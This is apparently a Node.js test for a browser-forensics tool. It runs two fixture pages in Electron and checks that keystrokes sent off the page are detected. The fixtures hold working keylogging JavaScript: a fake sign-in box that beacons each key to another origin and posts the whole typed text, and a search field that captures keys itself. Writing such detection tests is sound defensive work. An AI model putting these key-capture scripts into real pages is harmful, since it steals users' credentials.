'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// Text typed with no input event. A page can draw its own box (divs, no input element) and take the keys at the document, or
// keep a real field but handle its keys itself (default prevented, the value written by script). The keys are journaled, but no input
// event ever gives a value, and the case model grouped only keys typed into fields that reported them: nothing tied what was typed to
// what was sent.
// Page A: a box made of divs; a keydown handler on the document collects the keys, and sends them joined to another site (localhost,
// while the page is 127.0.0.1) when 16 are held, and one key per request as they are typed. Page B: an <input> whose keydown is
// cancelled, the page keeping the text itself and sending it joined.
// Expected (case model): the joined keys are a typed source ("the page, outside any field (keys with no input event)" / "Query (keys
// that gave no input event)") with a data flow to localhost; page A's keys are also reported as sent one per request. Loopback only; made up.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const TEXT = 'fwr nofield typed 7q2x'; // made up; lower case and digits, so every key is one printable key

const PAGE_A = `<!doctype html><html><body><h1>Sign in</h1><div id="box" style="width:300px;height:30px;border:1px solid #888"></div>
<script>
var held = ''; var sent = false; var other = location.protocol + '//localhost:' + location.port;
document.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; held += e.key; document.getElementById('box').textContent = held.replace(/./g, '*');
  new Image().src = other + '/hit/k?c=' + encodeURIComponent(e.key) + '&n=' + held.length;
  if (held.length === ${TEXT.length} && !sent) { sent = true; fetch(other + '/hit/joined', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ user: 'someone', t: held }) }); } });
</script></body></html>`;
const PAGE_B = `<!doctype html><html><body><h1>Search</h1><input id="q" name="query" aria-label="Query" style="width:300px">
<script>
var held = ''; var sent = false; var other = location.protocol + '//localhost:' + location.port; var q = document.getElementById('q');
q.addEventListener('keydown', function (e) { if (e.key.length !== 1) return; e.preventDefault(); held += e.key; q.value = held;
  if (held.length === ${TEXT.length} && !sent) { sent = true; fetch(other + '/hit/joined', { method: 'POST', mode: 'no-cors', body: 'q=' + encodeURIComponent(held) }); } });
</script></body></html>`;

function run(PAGE, id, extraEnv) {
  return new Promise((resolve, reject) => {
    const hits = [];
    const srv = http.createServer((q, s) => {
      if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
      if (q.url.startsWith('/hit/')) { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.push(q.url.split('?')[0] + ' ' + Buffer.concat(b).toString()); s.end('ok'); }); return; }
      s.end('');
    });
    srv.listen(0, () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '3500', FWR_LURE_TYPE: TEXT, FWR_LURE_TYPE_KEYS: 'real', ...extraEnv };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
      child.on('exit', (code) => { srv.close(); resolve({ code, log, hits }); });
      child.on('error', reject);
    });
  });
}
async function load(r, id) {
  assert.equal(r.code, 0, r.log.slice(-1500)); const m = r.log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
  assert.ok(r.hits.some((h) => h.startsWith('/hit/joined') && h.includes(id === 'B' ? encodeURIComponent(TEXT) : TEXT)), id + ': the page sent what was typed: ' + r.log.slice(-500) + JSON.stringify(r.hits.slice(-2)));
  const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse);
  ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const M = require('../lib/case-model'); const mod = M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }); const es = mod.events || ev;
  const v = await verifyCase(dir); assert.equal(v.valid, true, id + ': the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
  return { ev, M, mod, es };
}

(async () => {
  // A: no field at all
  const a = await load(await run(PAGE_A, 'no-field-keys', { FWR_LURE_TYPE_FOCUSED: '1' }), 'A');
  assert.equal(a.ev.filter((e) => e.type === 'input').length, 0, 'no input event was fired'); assert.ok(a.ev.filter((e) => e.type === 'keydown' && e.key.length === 1).length >= TEXT.length, 'the keys are journaled');
  const fa = a.M.deriveDataFlows(a.mod, a.es).flows.filter((r) => r.source.kind === 'typed'); const whole = fa.find((r) => r.source.value === TEXT);
  assert.ok(whole && whole.source.label === 'the page, outside any field (keys with no input event)' && whole.host === 'localhost' && /body/.test(whole.where), 'the joined keys are found in what was sent to the other site: ' + JSON.stringify(fa.map((r) => [r.source.label, r.source.value.length, r.host, r.where, r.encoding]).slice(0, 6)));
  const ca = a.M.deriveCaptureChannels(a.mod, a.es); const one = ca.keys_one_by_one.find((k) => k.host === 'localhost'); assert.ok(one && one.field === 'the page, outside any field' && one.keys >= 12, 'and the keys sent one per request: ' + JSON.stringify(ca.keys_one_by_one.map((k) => [k.field, k.host, k.keys])));
  const oa = a.M.deriveObservations(a.mod, a.es, a.M.extractIndicators(a.mod, a.es)); assert.ok(oa.some((o) => o.id === 'keystrokes-sent-one-by-one' && /Keys typed into "the page, outside any field" were sent to localhost/.test(o.title)), JSON.stringify(oa.filter((o) => /key|typed/.test(o.id)).map((o) => o.title)));
  // B: a field whose keys the page handles itself
  const b = await load(await run(PAGE_B, 'no-input-event-keys', { FWR_LURE_TYPE_FIELD: 'text' }), 'B');
  assert.equal(b.ev.filter((e) => e.type === 'input').length, 0, 'B: the field fired no input event');
  const fb = b.M.deriveDataFlows(b.mod, b.es).flows.filter((r) => r.source.kind === 'typed'); const wb = fb.find((r) => r.source.value === TEXT);
  assert.ok(wb && wb.source.label === 'Query (keys that gave no input event)' && wb.host === 'localhost' && /URL-encoded|as written/.test(wb.encoding), 'B: the joined keys are a typed source: ' + JSON.stringify(fb.map((r) => [r.source.label, r.source.value.length, r.host, r.encoding]).slice(0, 6)));
  console.log(JSON.stringify({ ok: true, test: 'text typed with no input event (no field, or a field that handles its own keys)', flows_no_field: fa.length, flows_field: fb.length }));
})().catch((e) => { console.error(e && e.stack || e); process.exit(1); });
